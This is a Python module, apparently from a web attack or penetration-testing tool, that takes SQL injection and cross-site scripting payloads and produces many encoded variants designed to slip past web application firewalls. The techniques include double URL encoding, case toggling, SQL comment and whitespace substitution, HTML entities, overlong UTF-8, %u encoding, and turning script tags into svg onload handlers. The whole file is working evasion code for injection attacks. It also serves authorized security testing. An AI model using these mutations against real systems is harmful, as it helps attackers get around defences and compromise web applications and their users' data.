#!/usr/bin/env python3
"""mutate.py - deterministic payload mutations for WAF-aware retries.

Each mutation is a (label, value). The engine still needs an application
oracle; a 200 response is not proof.
"""
import re
from urllib.parse import quote


def _toggle_case(payload):
    return "".join(c.upper() if i % 2 else c.lower()
                   for i, c in enumerate(payload))


def _sql_comment(payload):
    return re.sub(r"\s+", "/**/", payload)


def _sql_tab(payload):
    return re.sub(r"\s+", "%09", payload)


def _sql_newline(payload):
    return re.sub(r"\s+", "%0a", payload)


def _sql_plus(payload):
    return re.sub(r"\s+", "+", payload)


def _numeric_entities(payload):
    return "".join(f"&#{ord(c)};" if c in "<>\"'/" else c for c in payload)


def _hex_entities(payload):
    return "".join(f"&#x{ord(c):x};" if c in "<>\"'/" else c for c in payload)


def _overlong_utf8(payload):
    mapping = {"<": "%C0%BC", ">": "%C0%BE", '"': "%C0%A2",
               "'": "%C0%A7", "/": "%C0%AF"}
    return "".join(mapping.get(c, c) for c in payload)


def _percent_u(payload):
    mapping = {"<": "%u003C", ">": "%u003E", '"': "%u0022",
               "'": "%u0027", "/": "%u002F"}
    return "".join(mapping.get(c, c) for c in payload)


def _byte_fallback(payload):
    # Apache Struts-style partial-byte fallback seen in the Brute sheet.
    return re.sub(r"%([0-9A-Fa-f])F", r"%\1K", payload)


XSS_VARIANTS = [
    ("script upper", lambda p: p.replace("<script", "<SCRIPT").replace("</script", "</SCRIPT")),
    ("script mixed", lambda p: p.replace("<script", "<ScRiPt").replace("</script", "</ScRiPt")),
    ("svg alt", lambda p: p.replace("<script>", "<svg onload=").replace("</script>", ">")),
    ("attr quote", lambda p: p.replace('"', "'")),
]


def variants(payload, kind="auto"):
    if not payload:
        return []
    kind = (kind or "auto").lower()
    out = [("raw", payload)]
    if kind in ("auto", "sql", "generic"):
        out += [
            ("url-encoded", quote(payload, safe="")),
            ("double-url-encoded", quote(quote(payload, safe=""), safe="")),
            ("case-toggle", _toggle_case(payload)),
            ("sql-comments", _sql_comment(payload)),
            ("sql-tab", _sql_tab(payload)),
            ("sql-newline", _sql_newline(payload)),
            ("sql-plus", _sql_plus(payload)),
            ("mixed-case-comments", _sql_comment(_toggle_case(payload))),
        ]
        if "'" in payload:
            out += [
                ("double-quote", payload.replace("'", '"')),
                ("html-entity-quote", payload.replace("'", "&#39;")),
                ("unicode-quote", payload.replace("'", "\uff07")),
            ]
    if kind in ("auto", "xss", "generic") and "<" in payload:
        out += [
            ("url-encoded", quote(payload, safe="")),
            ("double-url-encoded", quote(quote(payload, safe=""), safe="")),
            ("case-toggle", _toggle_case(payload)),
        ]
        for label, fn in XSS_VARIANTS:
            out.append((label, fn(payload)))
        out += [
            ("html-entities", payload.replace("<", "&lt;").replace(">", "&gt;")),
            ("numeric-entities", _numeric_entities(payload)),
            ("hex-entities", _hex_entities(payload)),
            ("overlong-utf8", _overlong_utf8(payload)),
            ("percent-u", _percent_u(payload)),
            ("byte-fallback", _byte_fallback(payload)),
        ]
    seen, final = set(), []
    for label, value in out:
        if value in seen or value == payload and label != "raw":
            continue
        seen.add(value)
        final.append((label, value))
    return final
